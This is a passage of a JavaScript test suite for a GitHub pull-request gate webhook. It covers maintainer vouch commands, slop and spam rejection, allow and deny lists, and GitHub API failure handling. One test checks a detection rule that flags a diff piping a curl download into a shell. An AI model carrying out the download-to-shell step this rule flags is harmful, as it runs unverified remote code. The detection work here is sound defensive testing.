  const pushed = w.gh.addPr(prMeta({head: SHA_B}), cleanDiff('test/utf8.test.mjs', 4));
  const sync = await w.send('pull_request', prEvent('synchronize', pushed, {before: SHA_A, after: SHA_B}));
  assert.deepEqual(sync.body.comment, {status: 'updated', id: opened.body.comment.id});
  assert.equal(w.sticky().length, 1);
  assert.equal(w.sticky()[0].edits, 1);
  assert.match(w.sticky()[0].body, new RegExp(`^- \\*\\*Commit:\\*\\* \`${SHA_B}\`$`, 'm'));
  const again = await w.send('pull_request', prEvent('edited', pushed));
  assert.deepEqual(again.body.comment, {status: 'unchanged', id: opened.body.comment.id});
  assert.equal(w.gh.calls.filter(c => c.method === 'PATCH').length, 1, 'an unchanged comment is not sent again');
  assert.deepEqual(w.gh.comments.filter(c => c.id === 11 || c.id === 12).map(c => c.edits), [0, 0]);
  assert.deepEqual(w.gh.checkRuns.map(c => [c.head_sha, c.conclusion]),
    [[SHA_A, 'neutral'], [SHA_A, 'neutral'], [SHA_B, 'neutral'], [SHA_B, 'neutral']]);
  // policyMode enforce turns the same decision into a failure.
  const enforced = await w.send('pull_request', prEvent('edited', pushed), {extra: {policyMode: 'enforce'}});
  assert.equal(enforced.body.conclusion, 'failure');
  assert.equal(w.gh.checkRuns.at(-1).conclusion, 'failure');
  assertPublishedClean(w.gh);
  assertPinned(w.gh);
});

test('Wave 75 /valun vouch: a collaborator pins a maintainer vouch to the exact head commit: pass_maintainer_vouch, success, recorded in memory and in the pilot state', async () => {
  const w = world();
  const meta = w.gh.addPr(prMeta(), cleanDiff());
  await w.send('pull_request', prEvent('opened', meta));
  const r = await w.send('issue_comment', vouchEvent({body: 'Checked the decoder tests.\r\n/valun vouch\r\n'}));
  assert.equal(r.status, 200);
  assert.deepEqual([r.body.decision, r.body.pass, r.body.conclusion, r.body.bond_action],
    ['pass_maintainer_vouch', true, 'success', 'maintainer_comment_vouch']);
  assert.deepEqual(r.body.vouch, {by: 'maintainer-mia', head_sha: SHA_A, applied: true});
  assert.deepEqual(r.body.vouch_attempt, {by: 'maintainer-mia', applied: true, recorded: true, persisted: true});
  const run = w.gh.checkRuns.at(-1);
  assert.deepEqual([run.head_sha, run.conclusion, run.output.title], [SHA_A, 'success', 'Passed: maintainer vouch for this commit']);
  assert.equal(w.sticky().length, 1);
  const body = w.sticky()[0].body;
  assert.ok(body.startsWith(`<!-- valun-gate -->\n<!-- valun-vouch:v1 sha=${SHA_A} by=maintainer-mia -->\n## Valun PR Gate: Fast-Tracked by Collaborator Vouch (\`@maintainer-mia\` ${MIDDOT} commit \`${SHA_A.slice(0, 12)}\`)\n`));
  assert.match(body, new RegExp(`^- \\*\\*Commit binding:\\*\\* \`${SHA_A}\` vouched by \`@maintainer-mia\``, 'm'));
  assert.match(body, /badge\/gate\.svg\?decision=pass_maintainer_vouch&/);
  assert.doesNotMatch(body, /Pass at `\$0` Cash/);
  const record = {key: 'acme/widgets#7', repo: 'acme/widgets', pull_number: 7, head_sha: SHA_A, by: 'maintainer-mia',
    comment_id: 31337, vouched_at: new Date(T0).toISOString()};
  assert.deepEqual(w.shared.vouches.get('acme/widgets#7'), record);
  assert.deepEqual(w.pilot.s.gitbills_github_vouches, [record]);
  assert.equal(w.pilot.saves, 1);
  // Later events on the same commit keep it, also after a restart (fresh memory) from the pilot's record.
  assert.equal((await w.send('pull_request', prEvent('edited', meta))).body.decision, 'pass_maintainer_vouch');
  const restarted = await w.send('pull_request', prEvent('reopened', meta), {extra: {vouches: createGithubVouchStore()}});
  assert.deepEqual([restarted.body.decision, restarted.body.conclusion], ['pass_maintainer_vouch', 'success']);
  assertPublishedClean(w.gh);
});

test('Wave 75 synchronize: a new head commit expires the previous commit\'s vouch automatically, and a push back does not revive it', async () => {
  const w = world();
  w.gh.addPr(prMeta(), cleanDiff());
  assert.equal((await w.send('issue_comment', vouchEvent())).body.conclusion, 'success');
  const pushed = w.gh.addPr(prMeta({head: SHA_B}), cleanDiff('test/utf8.test.mjs', 4));
  const sync = await w.send('pull_request', prEvent('synchronize', pushed, {before: SHA_A, after: SHA_B}));
  assert.deepEqual([sync.body.decision, sync.body.conclusion, sync.body.head_sha, sync.body.vouch, sync.body.vouch_expired],
    ['needs_endorsement_or_bond', 'neutral', SHA_B, null, true]);
  assert.equal(w.shared.vouches.get('acme/widgets#7'), null);
  assert.deepEqual(w.pilot.s.gitbills_github_vouches, []);
  assert.deepEqual(w.gh.checkRuns.at(-1).head_sha, SHA_B);
  assert.equal(w.gh.checkRuns.at(-1).conclusion, 'neutral');
  assert.doesNotMatch(w.sticky()[0].body, /valun-vouch:v1|Commit binding/);
  const back = w.gh.addPr(prMeta({head: SHA_A}), cleanDiff());
  const forced = await w.send('pull_request', prEvent('synchronize', back, {before: SHA_B, after: SHA_A}));
  assert.deepEqual([forced.body.decision, forced.body.conclusion], ['needs_endorsement_or_bond', 'neutral']);
  // A fresh vouch on the new head passes it again.
  w.clock.now = T0 + 60_000;
  const again = await w.send('issue_comment', vouchEvent({createdAt: new Date(T0 + 50_000).toISOString()}));
  assert.deepEqual([again.body.decision, again.body.vouch.head_sha], ['pass_maintainer_vouch', SHA_A]);
});

test('Wave 75 /valun vouch refusals: the PR author, outsiders, bots, inline, quoted or fenced mentions, a shortened SHA and a stale comment change nothing', async () => {
  const w = world();
  w.gh.addPr(prMeta(), cleanDiff());
  const cases = [
    [{login: 'newcomer', association: 'COLLABORATOR'}, 'vouch_self_refused'],
    [{login: 'NewComer', association: 'OWNER'}, 'vouch_self_refused'],
    [{login: 'random-ray', association: 'CONTRIBUTOR'}, 'vouch_unauthorized', 'not_a_maintainer'],
    [{login: 'random-ray', association: 'NONE'}, 'vouch_unauthorized', 'not_a_maintainer'],
    [{login: 'first-timer', association: 'FIRST_TIME_CONTRIBUTOR'}, 'vouch_unauthorized', 'not_a_maintainer'],
    [{login: 'helper[bot]', association: 'MEMBER', type: 'Bot'}, 'vouch_unauthorized', 'bot_account'],
    [{login: 'scripted', association: 'COLLABORATOR', type: 'Bot'}, 'vouch_unauthorized', 'bot_account'],
    [{login: 'helper[bot]', association: 'OWNER', type: 'User'}, 'vouch_unauthorized', 'bot_account'],
    [{body: 'Type /valun vouch once you have read it'}, 'no_vouch_command'],
    [{body: '> /valun vouch'}, 'no_vouch_command'],
    [{body: 'Run this:\n```\n/valun vouch\n```'}, 'no_vouch_command'],
    [{body: `/valun vouch ${SHA_A.slice(0, 12)}`}, 'vouch_sha_not_full'],
    [{createdAt: new Date(T0 - 601_000).toISOString()}, 'vouch_comment_stale'],
    [{createdAt: new Date(T0 + 3_600_000).toISOString()}, 'vouch_comment_stale'],
    [{createdAt: 'yesterday'}, 'vouch_comment_stale'],
    [{state: 'closed'}, 'pull_request_not_open'],
  ];
  for (const [over, reason, detail] of cases) {
    const r = await w.send('issue_comment', vouchEvent(over));
    assert.equal(r.status, 200);
    assert.deepEqual([r.body.ok, r.body.ignored, r.body.reason, r.body.detail], [true, true, reason, detail], JSON.stringify(over));
  }
  assert.equal(w.gh.calls.length, 0, 'refused before any GitHub call');
  // The author as GitHub's API names it is refused too, when the payload does not say.
  const unnamed = vouchEvent({login: 'newcomer'});
  delete unnamed.issue.user;
  assert.equal((await w.send('issue_comment', unnamed)).body.reason, 'vouch_self_refused');
  assert.equal(w.gh.calls.filter(c => c.method !== 'GET' && !c.path.startsWith('/app/')).length, 0, 'no write');
  assert.deepEqual([w.gh.comments.length, w.gh.checkRuns.length, w.shared.vouches.size], [0, 0, 0]);
  assert.equal(w.pilot.s.gitbills_github_vouches, undefined);
});

test('Wave 75 /valun vouch never overrides Layer 1: a collaborator\'s vouch on a slop PR is still reject_slop and failure, and nothing is recorded', async () => {
  const w = world();
  w.gh.addPr(prMeta({title: 'Add agent notes'}), SLOP_DIFF);
  const r = await w.send('issue_comment', vouchEvent({login: 'owner-olga', association: 'OWNER'}));
  assert.deepEqual([r.body.decision, r.body.pass, r.body.slop_detected, r.body.conclusion, r.body.vouch],
    ['reject_slop', false, true, 'failure', null]);
  assert.deepEqual(r.body.vouch_attempt, {by: 'owner-olga', applied: false, recorded: false, reason: 'slop_detected'});
  assert.deepEqual([w.shared.vouches.size, w.pilot.s.gitbills_github_vouches], [0, undefined]);
  assert.equal(w.gh.checkRuns.at(-1).conclusion, 'failure');
  const body = w.sticky()[0].body;
  assert.match(body, /^## Valun PR Gate: Rejected \(`slop_detected`\)$/m);
  assert.match(body, /^- \*\*Vouch:\*\* `@owner-olga` commented `\/valun vouch`; not applied: a vouch never overrides the slop checks\.$/m);
  assert.doesNotMatch(body, /valun-vouch:v1/);
  // A bounty payout comment in the body is slop as well; its reason code is published without the forbidden word.
  w.gh.addPr(prMeta({number: 8, body: 'Fixes the parser.\n<!-- algora-payout: @someone -->'}), cleanDiff());
  const payout = await w.send('pull_request', prEvent('opened', w.gh.prs.get(8).meta));
  assert.deepEqual([payout.body.decision, payout.body.conclusion], ['reject_slop', 'failure']);
  assert.match(w.sticky(8)[0].body, /`bounty_payout_\[omitted\]_spam`/);
  assertPublishedClean(w.gh);
});

test('Wave 75 explicit /valun vouch <sha>: the named commit must be the PR head (head_sha_mismatch once the PR moved)', async () => {
  const w = world();
  w.gh.addPr(prMeta({head: SHA_B}), cleanDiff('test/utf8.test.mjs', 4));
  const moved = await w.send('issue_comment', vouchEvent({body: `Reviewed ${SHA_A.slice(0, 7)}.\n/valun vouch ${SHA_A}`}));
  assert.equal(moved.status, 200);
  assert.deepEqual([moved.body.ignored, moved.body.reason, moved.body.vouched_sha, moved.body.head_sha], [true, 'head_sha_mismatch', SHA_A, SHA_B]);
  assert.deepEqual([w.gh.comments.length, w.gh.checkRuns.length, w.shared.vouches.size], [0, 0, 0]);
  const exact = await w.send('issue_comment', vouchEvent({body: `/valun vouch ${SHA_B.toUpperCase()}`}));
  assert.deepEqual([exact.body.decision, exact.body.conclusion, exact.body.vouch.head_sha], ['pass_maintainer_vouch', 'success', SHA_B]);
  assert.equal(w.gh.checkRuns.at(-1).head_sha, SHA_B);
});

test('Wave 75 security: a high or critical static signal fails the check whatever the gate decides, with its remediation in the sticky comment', async () => {
  const w = world();
  w.gh.addPr(prMeta({title: 'Speed up the setup script'}), CURL_DIFF);
  const r = await w.send('pull_request', prEvent('opened', w.gh.prs.get(7).meta));
  assert.deepEqual([r.body.decision, r.body.slop_detected, r.body.conclusion], ['needs_endorsement_or_bond', false, 'failure']);
  assert.deepEqual(r.body.security, {signal_count: 1, blocking_signals: 1, risk_grade: 'C'});
  const body = w.sticky()[0].body;
  assert.match(body, /^## Valun PR Gate: Security Review Required \(1 high or critical signal\)$/m);
  assert.match(body, /^### Security Signals \(1 high or critical signal\)$/m);
  assert.match(body, /^- \*\*critical\*\* `curl_pipe_shell` in `scripts\/setup\.sh` \(diff line 6\): Download the script to a file, verify a pinned checksum or signature, then run it; never pipe a download into a shell\.$/m);
  assert.equal(w.gh.checkRuns.at(-1).output.title, 'Security review required: 1 high or critical signal');
  // A maintainer's vouch passes the gate, but the signal still fails the check.
  const vouched = await w.send('issue_comment', vouchEvent());
  assert.deepEqual([vouched.body.decision, vouched.body.pass, vouched.body.conclusion], ['pass_maintainer_vouch', true, 'failure']);
  // So does an owner's own pull request.
  w.gh.addPr(prMeta({number: 9, login: 'owner-olga', association: 'OWNER'}), CURL_DIFF);
  const owner = await w.send('pull_request', prEvent('opened', w.gh.prs.get(9).meta));
  assert.deepEqual([owner.body.decision, owner.body.pass, owner.body.conclusion], ['pass_maintainer', true, 'failure']);
  assertPublishedClean(w.gh);
});

test('Wave 75 VOUCHED.td: read from the default branch only; a denounced author fails, a vouched one passes, and a PR that edits the list never passes on it', async () => {
  const w = world();
  w.gh.files.set('.github/VOUCHED.td@main', '# vouched by the maintainers\ntrusted-tom\n-denounced-dan Spammed five repositories\n');
  w.gh.addPr(prMeta({number: 21, login: 'trusted-tom'}), cleanDiff());
  w.gh.addPr(prMeta({number: 22, login: 'denounced-dan'}), cleanDiff());
  w.gh.addPr(prMeta({number: 23, login: 'trusted-tom'}), cleanDiff('.github/VOUCHED.td', 1));
  const tom = await w.send('pull_request', prEvent('opened', w.gh.prs.get(21).meta));
  assert.deepEqual([tom.body.decision, tom.body.conclusion, tom.body.vouched_td], ['pass_vouched_td', 'success', {path: '.github/VOUCHED.td', status: 'vouched'}]);
  assert.match(w.sticky(21)[0].body, /^- \*\*VOUCHED\.td:\*\* `vouched` \(`valun-vouch-td\/1` from `\.github\/VOUCHED\.td`: 1 vouched, 1 denounced, /m);
  const dan = await w.send('pull_request', prEvent('opened', w.gh.prs.get(22).meta));
  assert.deepEqual([dan.body.decision, dan.body.conclusion], ['reject_denounced_author', 'failure']);
  assert.equal(w.gh.checkRuns.at(-1).output.title, 'Rejected: author denounced in VOUCHED.td');
  assert.doesNotMatch(w.sticky(22)[0].body, /badge\/gate\.svg/, 'no gate badge for a denounced author');
  assert.doesNotMatch(w.sticky(22)[0].body, /Spammed/, 'nothing of the list text is published');
  const danVouch = await w.send('issue_comment', vouchEvent({number: 22, author: 'denounced-dan'}));
  assert.deepEqual([danVouch.body.decision, danVouch.body.conclusion, danVouch.body.vouch_attempt.reason],
    ['reject_denounced_author', 'failure', 'author_denounced']);
  const edit = await w.send('pull_request', prEvent('opened', w.gh.prs.get(23).meta));
  assert.deepEqual([edit.body.decision, edit.body.conclusion], ['needs_endorsement_or_bond', 'neutral']);
  assert.ok(edit.body.scope_reasons.includes('touches_vouch_list'));
  const reads = w.gh.calls.filter(c => c.path.includes('/contents/'));
  assert.ok(reads.length >= 4);
  for (const c of reads) {
    assert.equal(new URL(c.url).searchParams.get('ref'), 'main', c.url);
    assert.ok(!c.url.includes(SHA_A) && !c.url.includes('feature'), 'never the pull request head');
  }
  // Only VOUCHED.td at the root: tried after .github/VOUCHED.td answers 404.
  const rooted = world();
  rooted.gh.files.set('VOUCHED.td@main', 'newcomer\n');
  rooted.gh.addPr(prMeta(), cleanDiff());
  const listed = await rooted.send('pull_request', prEvent('opened', rooted.gh.prs.get(7).meta));
  assert.deepEqual(listed.body.vouched_td, {path: 'VOUCHED.td', status: 'vouched'});
  assertPublishedClean(w.gh);
});

test('Wave 75 a pull request that moves while it is read is left to the newer event: no comment, no check run', async () => {
  const w = world();
  w.gh.addPr(prMeta({head: SHA_B}), cleanDiff('test/utf8.test.mjs', 4));
  const stale = await w.send('pull_request', prEvent('opened', prMeta({head: SHA_A})));
  assert.deepEqual([stale.status, stale.body.ignored, stale.body.reason, stale.body.head_sha, stale.body.payload_head_sha],
    [200, true, 'head_moved', SHA_B, SHA_A]);
  // A vouch whose pull request is pushed between the reads is not pinned to either commit.
  w.gh.metaReads = 0;
  w.gh.onMetaRead = (pr, n) => { if (n === 2) pr.meta = {...pr.meta, head: {...pr.meta.head, sha: SHA_A}}; };
  const raced = await w.send('issue_comment', vouchEvent());
  assert.deepEqual([raced.body.ignored, raced.body.reason], [true, 'head_moved']);
  assert.deepEqual([w.gh.comments.length, w.gh.checkRuns.length, w.shared.vouches.size], [0, 0, 0]);
});

test('Wave 75 forbidden words: names from the pull request never put one in a comment or a check run, and links still resolve', async () => {
  const w = world({repo: 'acme/token-tools'});
  const meta = w.gh.addPr(prMeta({repo: 'acme/token-tools', login: 'tokenmaster'}), cleanDiff('src/wallet/crypto_utils.test.mjs'));
  const first = await w.send('pull_request', prEvent('opened', meta));
  assert.deepEqual([first.status, first.body.repo, first.body.conclusion], [200, 'acme/token-tools', 'neutral']);
  const before = w.sticky()[0].body;
  assert.match(before, /`src\/\[omitted\]\/\[omitted\]_utils\.test\.mjs`/);
  assert.doesNotMatch(before, /npx --yes/, 'a command naming the repository is not printed');
  assert.match(before, /the one-line command is on the \[Live Scorecard\]\(/);
  const vouched = await w.send('issue_comment', vouchEvent({repo: 'acme/token-tools', author: 'tokenmaster', login: 'bitcoin-bob'}));
  assert.equal(vouched.body.decision, 'pass_maintainer_vouch');
  const body = w.sticky()[0].body;
  assert.match(body, /vouched by `@\[omitted\]-bob`/);
  assert.doesNotMatch(body, /valun-vouch:v1/, 'no binding marker for a login holding a forbidden word');
  const scorecard = /\[Live Scorecard\]\((https:\/\/valun\.tech\/gate\?pr=[^)]+)\)/.exec(body)[1];
  assert.equal(new URL(scorecard).searchParams.get('pr'), 'acme/token-tools#7');
  const badge = /\[!\[Valun PR Gate\]\(([^)]+)\)\]/.exec(body)[1];
  assert.equal(new URL(badge).searchParams.get('repo'), 'acme/token-tools');
  assert.equal(new URL(w.gh.checkRuns.at(-1).details_url).searchParams.get('pr'), 'acme/token-tools#7');
  assertPublishedClean(w.gh);
});

test('Wave 75 standalone repository webhook: githubToken only reads unless postBack: true; a check run GitHub refuses (403) is reported, not retried', async () => {
  const credential = `ghp_${randomBytes(18).toString('hex')}`;
  const readOnly = world({options: {appId: undefined, privateKeyPem: undefined, githubToken: credential}});
  readOnly.gh.addPr(prMeta(), cleanDiff());
  const evaluated = await readOnly.send('pull_request', prEvent('opened', readOnly.gh.prs.get(7).meta));
  assert.deepEqual([evaluated.body.decision, evaluated.body.conclusion, evaluated.body.post_back, evaluated.body.comment, evaluated.body.check_run],
    ['needs_endorsement_or_bond', 'neutral', false, null, null]);
  assert.equal(readOnly.gh.exchanges.length, 0);
  assert.ok(readOnly.gh.calls.every(c => c.method === 'GET' && c.headers.Authorization === `Bearer ${credential}`));

  const w = world({options: {appId: undefined, privateKeyPem: undefined, githubToken: credential, postBack: true, botLogin: 'gate-keeper'}});
  w.gh.identities.set(credential, {login: 'gate-keeper', type: 'User'});
  w.gh.addPr(prMeta(), cleanDiff());
  w.gh.failures.push({method: 'POST', match: /\/check-runs$/, status: 403});
  const r = await w.send('pull_request', prEvent('opened', w.gh.prs.get(7).meta));
  assert.equal(r.status, 200);
  assert.deepEqual(r.body.check_run, {status: 'refused', http_status: 403, transient: false, conclusion: 'neutral'});
  assert.equal(r.body.comment.status, 'created');
  const second = await w.send('pull_request', prEvent('edited', w.gh.prs.get(7).meta));
  assert.deepEqual([second.body.comment.status, second.body.check_run.status], ['unchanged', 'created']);
  assert.equal(w.gh.comments.filter(c => c.user.login === 'gate-keeper').length, 1, 'the configured login\'s comment is edited in place');
  // Without postBack and without a credential: an anonymous read of a public repository, nothing published.
  const anonymous = world({options: {appId: undefined, privateKeyPem: undefined}});
  anonymous.gh.addPr(prMeta(), cleanDiff());
  const plainRead = await anonymous.send('pull_request', prEvent('opened', anonymous.gh.prs.get(7).meta));
  assert.deepEqual([plainRead.body.decision, plainRead.body.post_back], ['needs_endorsement_or_bond', false]);
  assert.ok(anonymous.gh.calls.every(c => c.headers.Authorization === undefined));
});

test('Wave 75 post-back failure: GitHub 5xx on a write is 502 github_postback_failed and the delivery is released for GitHub\'s redelivery; read failures map to 404, 429 and 502', async () => {
  const w = world();
  const meta = w.gh.addPr(prMeta(), cleanDiff());
  w.gh.failures.push({method: 'POST', match: /\/check-runs$/, status: 502});
  const failed = await w.send('pull_request', prEvent('opened', meta), {id: 'redeliver-me', unique: false});
  assert.equal(failed.status, 502);
  assert.deepEqual([failed.body.ok, failed.body.error, failed.body.decision], [false, 'github_postback_failed', 'needs_endorsement_or_bond']);
  assert.equal(failed.body.comment.status, 'created');
  assert.deepEqual(failed.body.check_run, {status: 'failed', http_status: 502, transient: true, conclusion: 'neutral'});
  assert.doesNotMatch(JSON.stringify(failed.body), /echo me/);
  const redelivered = await w.send('pull_request', prEvent('opened', meta), {id: 'redeliver-me', unique: false});
  assert.equal(redelivered.status, 200);
  assert.deepEqual([redelivered.body.comment.status, redelivered.body.check_run.status], ['unchanged', 'created']);
  assert.equal(w.sticky().length, 1);
  w.gh.failures.push({method: 'GET', match: /\/pulls\/7$/, status: 403, headers: {'x-ratelimit-remaining': '0'}});
  await assert.rejects(w.send('pull_request', prEvent('edited', meta)), isError('github_rate_limited', 429));
  w.gh.failures.push({method: 'GET', match: /\/pulls\/7$/, status: 403});
  await assert.rejects(w.send('pull_request', prEvent('edited', meta)),
    e => isError('github_fetch_failed', 502)(e) && e.extra.github_status === 403 && !/echo me/.test(e.message));
  await assert.rejects(w.send('pull_request', prEvent('opened', prMeta({number: 99}))), isError('pr_not_found', 404));
  w.gh.failures.push({method: 'GET', match: /\/issues\/7\/comments$/, status: 500});
  const listFailed = await w.send('pull_request', prEvent('edited', meta));
  assert.deepEqual([listFailed.status, listFailed.body.comment.status], [502, 'failed']);
});

test('Wave 75 installation access is cached per installation and repository until 5 minutes before it ends; an installation without contents read falls back', async () => {
  const w = world();
  const meta = w.gh.addPr(prMeta(), cleanDiff());
  await w.send('pull_request', prEvent('opened', meta));
  await w.send('pull_request', prEvent('edited', meta));
  assert.equal(w.gh.exchanges.length, 1);
  w.clock.now = T0 + 3_600_000 - 300_000;
  await w.send('pull_request', prEvent('edited', meta));
  assert.equal(w.gh.exchanges.length, 2, 'renewed 5 minutes before the end');
  assert.deepEqual(w.gh.exchanges.map(e => e.installation), [INSTALLATION_ID, INSTALLATION_ID]);

  const older = world();
  older.gh.denyContents = true;
  older.gh.files.set('.github/VOUCHED.td@main', 'newcomer\n');
  older.gh.addPr(prMeta(), cleanDiff());
  const r = await older.send('pull_request', prEvent('opened', older.gh.prs.get(7).meta));
  assert.deepEqual(older.gh.exchanges.map(e => e.body.permissions),
    [{contents: 'read', pull_requests: 'write', checks: 'write'}, {pull_requests: 'write', checks: 'write'}]);
  assert.deepEqual([r.body.decision, r.body.conclusion], ['pass_vouched_td', 'success']);
  for (const c of older.gh.calls.filter(x => x.path.includes('/contents/'))) assert.equal(c.headers.Authorization, undefined, 'read without the installation');
  assert.equal(older.gh.checkRuns.length, 1);
});

test('Wave 75 private repositories are ignored unless allowPrivateRepos; then no public link names them', async () => {
  const w = world();
  const meta = w.gh.addPr(prMeta({isPrivate: true}), cleanDiff());
  const event = {...prEvent('opened', meta), repository: repository('acme/widgets', {private: true, visibility: 'private'})};
  const r = await w.send('pull_request', event);
  assert.deepEqual([r.body.ignored, r.body.reason], [true, 'private_repository']);
  assert.equal(w.gh.calls.length, 0);
  const allowed = await w.send('pull_request', event, {extra: {allowPrivateRepos: true}});
  assert.deepEqual([allowed.body.decision, allowed.body.conclusion], ['needs_endorsement_or_bond', 'neutral']);
  assert.doesNotMatch(w.sticky()[0].body, /valun\.tech\/gate\?pr=|badge\/gate\.svg/);
  assert.equal(w.gh.checkRuns[0].details_url, undefined);
});

test('Wave 75 a diff over 256 KiB is checked up to its last whole file and never passes as success', async () => {
  const w = world();
  const big = [1, 2, 3, 4].map(i => cleanDiff(`test/part${i}.test.mjs`, 3000)).join('');
  assert.ok(Buffer.byteLength(big) > 262_144);
  w.gh.addPr(prMeta({login: 'owner-olga', association: 'OWNER'}), big);
  const r = await w.send('pull_request', prEvent('opened', w.gh.prs.get(7).meta));
  assert.deepEqual([r.body.decision, r.body.pass, r.body.truncated_diff, r.body.conclusion], ['pass_maintainer', true, true, 'neutral']);
  assert.ok(r.body.scope_reasons.includes('truncated_diff_manual_review'));
  assert.equal(w.gh.checkRuns.at(-1).output.title, 'Partial check: only the first 256 KiB of the diff was read');
  assert.match(w.sticky()[0].body, /^- \*\*Diff audit:\*\* 3 files \(\+9000\/-0, /m);
  // One hunk larger than the cap cannot be checked in part.
  w.gh.addPr(prMeta({number: 8}), cleanDiff('test/huge.test.mjs', 12_000));
  const huge = await w.send('pull_request', prEvent('opened', w.gh.prs.get(8).meta));
  assert.deepEqual([huge.body.ignored, huge.body.reason], [true, 'diff_too_large']);
});

test('Wave 75 parseVouchCommand: one standalone line, outside quotes and fenced code; a full SHA pins, a shortened one is refused', () => {
  assert.deepEqual(parseVouchCommand('/valun vouch'), {sha: null});
  assert.deepEqual(parseVouchCommand('LGTM!\r\n/valun vouch\r\n'), {sha: null});
  assert.deepEqual(parseVouchCommand(`  /Valun   VOUCH ${SHA_A.toUpperCase()}  `), {sha: SHA_A});
  assert.deepEqual(parseVouchCommand('/valun vouch @newcomer'), {sha: null});
  assert.deepEqual(parseVouchCommand('/valun vouch abc1234'), {invalid: 'vouch_sha_not_full'});
  assert.deepEqual(parseVouchCommand('```\ncode\n```\n/valun vouch'), {sha: null});
  for (const none of [undefined, null, 42, '', 'please /valun vouch', '/valun vouched', '/valun vouch now please', '> /valun vouch',
    '```\n/valun vouch\n```', '~~~\n/valun vouch\n~~~', '```\n~~~\n/valun vouch\n```', `/valun vouch ${'a'.repeat(41)}`, '`/valun vouch`'])
    assert.equal(parseVouchCommand(none), null, String(none));
});

test('Wave 75 githubWebhookOptionsFromEnv: the route\'s settings, with a one-line App key\'s \\n escapes restored', () => {
  const options = githubWebhookOptionsFromEnv({GITBILLS_GITHUB_WEBHOOK_SECRET: SECRET, GITBILLS_GITHUB_APP_ID: String(APP_ID),
    GITBILLS_GITHUB_APP_PRIVATE_KEY: PEM.replace(/\n/g, '\\n'), GITBILLS_GITHUB_POST_BACK: 'false', GITBILLS_GITHUB_POLICY_MODE: 'enforce'});
  assert.deepEqual({...options, privateKeyPem: undefined}, {secret: SECRET, appId: String(APP_ID), privateKeyPem: undefined,
    githubToken: undefined, postBack: false, botLogin: undefined, policyMode: 'enforce'});
  assert.equal(options.privateKeyPem, PEM);
  assert.equal(mintGithubAppJwt({appId: options.appId, privateKeyPem: options.privateKeyPem, nowSec: NOW_SEC}),
    mintGithubAppJwt({appId: APP_ID, privateKeyPem: PEM, nowSec: NOW_SEC}));
  assert.deepEqual(githubWebhookOptionsFromEnv({}), {secret: undefined, appId: undefined, privateKeyPem: undefined,
    githubToken: undefined, postBack: undefined, botLogin: undefined, policyMode: 'advisory'});
});

test('Wave 75 source hygiene: both files scan clean under the 14 static security rules and hold none of the publishing script\'s private words', t => {
  const files = ['lib/pilot/gitbills-app-webhook.mjs', 'test/wave75-github-app-webhook.unit.test.mjs'];
  const hidden = cp => (cp >= 0x200b && cp <= 0x200f) || (cp >= 0x202a && cp <= 0x202e) || (cp >= 0x2060 && cp <= 0x2064) || cp === 0xfeff;
  for (const f of files) {
    const text = fs.readFileSync(path.join(root, f), 'utf8');
    const lines = text.split('\n');
    const diff = `diff --git a/${f} b/${f}\nnew file mode 100644\n--- /dev/null\n+++ b/${f}\n@@ -0,0 +1,${lines.length} @@\n${lines.map(l => `+${l}`).join('\n')}\n`;
    assert.deepEqual(runDeepStaticSignals(diff).signals, [], f);
    assert.ok(![...text].some(c => hidden(c.codePointAt(0))), `${f}: no invisible characters`);
  }
  const script = path.join(root, 'scripts', 'ops', 'sync-open.py');
  if (!fs.existsSync(script)) { t.skip('the publishing script is not part of this copy'); return; }
  const py = fs.readFileSync(script, 'utf8');
  const leaks = [...(/^LEAKS = \[([^\]]*)\]/m.exec(py)?.[1] ?? '').matchAll(/'((?:[^'\\]|\\.)*)'/g)].map(m => m[1].replace(/\\\\/g, '\\'));
  const added = [...(/^ADDED_LEAKS = \[([\s\S]*?)^\]/m.exec(py)?.[1] ?? '').matchAll(/r'((?:[^'\\]|\\.)*)'/g)].map(m => new RegExp(m[1], 'i'));
  assert.ok(leaks.length >= 8 && added.length >= 8, `the lists were read: ${leaks.length}, ${added.length}`);
  for (const f of files) {
    const text = fs.readFileSync(path.join(root, f), 'utf8');
    for (const word of leaks) assert.ok(!text.includes(word), `${f} holds a private word`);
    for (const re of added) assert.doesNotMatch(text, re, f);
  }
});
